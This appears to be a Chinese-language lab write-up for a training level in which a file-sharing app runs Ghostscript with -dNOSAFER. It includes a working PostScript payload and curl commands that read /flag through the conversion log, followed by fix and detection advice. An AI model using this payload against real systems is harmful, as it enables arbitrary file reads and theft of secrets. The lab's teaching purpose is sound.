# 37 对外分享（Prism Delivery）WriteUp

## 1. 关卡信息

- 系统：Prism Delivery（对外文件分享平台，四个独立站点：打印队列 / 邮件附件网关 / Wiki 媒体库 / 样例预览）
- 栈：Python 3.13 + GPL Ghostscript 10.05.1（Debian bookworm）
- 镜像：upload-labs-next/prism-37:1（同一镜像五容器）；端口 18737 打印、18738 邮件、18739 Wiki、18740 样例、18741 收紧内核对照（均仅 127.0.0.1）
- flag：环境变量 LAB_FLAG 写入容器 /flag（root 444，无换行）
- 机制依据：Ghostscript 以 -dNOSAFER 运行时 PostScript 的 file 操作符可读任意文件；研究台账锚点 Upload2Shell（pwn.ai）与 CVE-2026-65640，研究者数据非本项目实测、CVE 记录未逐字核验（见第 9 节）

## 2. 环境与启动

```bash
cd upload-labs-next
docker compose -f systems/prism-delivery/levels/37-outbound-share/docker/docker-compose.yaml up -d --build
LAB_PORT=18737 bash systems/prism-delivery/levels/37-outbound-share/checks/solve.sh
```

四个业务容器均为 `GS_MODE=legacy`（历史转换脚本参数 -dNOSAFER），对照容器 `GS_MODE=hardened`（-dSAFER）。各容器数据卷独立，构成跨宿主隔离。

## 3. 业务链路

每站同一形态、不同业务语言：首页（品牌与统计）→ 提交 .ps 文件（须以 %!PS 开头、≤2 MB）→ 渲染内核生成版面预览（preview.png）与转换日志（convert.log）→ 详情页查看预览与日志、下载日志。

内核调用（src/prism.py `run_kernel()`）：`gs <-dNOSAFER|-dSAFER> -dBATCH -dNOPAUSE -sDEVICE=png16m -r72 -sOutputFile=<预览> <输入>`，stdout/stderr 落入转换日志。

## 4. 相关源码

- `systems/prism-delivery/levels/37-outbound-share/src/prism.py`
  - `run_kernel()`：组装 gs 参数；GS_MODE 决定 -dNOSAFER / -dSAFER
  - `do_POST(/submit)`：扩展名、大小、`%!PS` 开头三项产品级校验（不审计 PostScript 内容）
  - `page_job()`：转换日志回显（HTML 转义）

## 5. 根因

Ghostscript 自 9.50 起默认 SAFER，但四个站点的历史转换脚本显式携带 -dNOSAFER：PostScript 的 file/readstring/print 操作符因此可读取渲染进程可达的任意文件并写入 stdout。应用把 gs 的 stdout 原样收录为「转换日志」对外展示，文件内容经日志页带出。上传校验（扩展名、%!PS 头）只管格式，不审计脚本内容，越过了「上传的是文档」与「文档是可执行脚本」之间的边界。

## 6. 复现步骤

```bash
cat > /tmp/read.ps <<'EOF'
%!PS-Adobe-3.0
/in (/flag) (r) file def
/buf 4096 string def
{ in buf readstring print not { in closefile exit } if } loop showpage
EOF
BASE=http://127.0.0.1:18737
loc=$(curl -s -o /dev/null -w "%{redirect_url}" -F "file=@/tmp/read.ps" $BASE/submit)
id=${loc##*id=}
curl -s "$BASE/logs/$id.log"    # 日志中含 /flag 内容
# 其余三站（18738/18739/18740）同一文件同样成立；对照站 18741 报 invalidfileaccess
```

注意 PostScript 细节：`readstring` 在文件尾返回 `(余量) false`，false 分支若不再 print 一次会丢掉最后一段（初版载荷因此读不到小文件）。

## 7. flag 获取与验证

GET /logs/<任务>.log 中含 /flag 内容。checks/solve.sh 对四站分别断言日志精确包含期望 flag（grep -oF 逐字符），另以 /etc/hostname 载荷佐证任意文件读取；对照站断言 invalidfileaccess 且无 flag、正常业务可用。

## 8. 修复建议

1. 渲染调用一律使用 -dSAFER（对照站配置），并追加 -dDELAYSAFER 之外的文件系统隔离（容器/seccomp）；
2. 转换日志对外展示前过滤敏感内容，或仅保存于内部审计；
3. 上传侧审计 PostScript 危险操作符（file、%pipe%、renamefile、deletefile）；
4. 跟踪 Ghostscript 安全公告，及时升级。

## 9. 与真实来源的差异声明

- 研究台账锚点为 Upload2Shell 研究者路径与 CVE-2026-65640（WordPress 相关）；**研究者数据非本项目实测，CVE 记录本次未能逐字核验**，不声称真实 CVE 复现；
- 实现机制为 Ghostscript 10.05.1 上实测的 -dNOSAFER 任意文件读取（真实 GS 行为），与「统一 GS 脆弱内核经四宿主各自调用路径」的规格一致；四宿主为自建业务界面，未复制任何真实产品代码与商标；
- 对照站即「修复 GS」对照（同镜像，-dSAFER）；GS 10.05.1 < 10.08.0 的版本事实仅作记录，不据此声称特定 CVE 可利用。

## 10. 检测与防御视角

- 审计命令行中的 -dNOSAFER / -dNODISPLAY 等危险参数；
- 监控 gs 子进程读取工作目录外文件的行为；
- 日志通道是数据外泄的高危面：任何回显子进程 stdout 的功能都应视为对外接口。
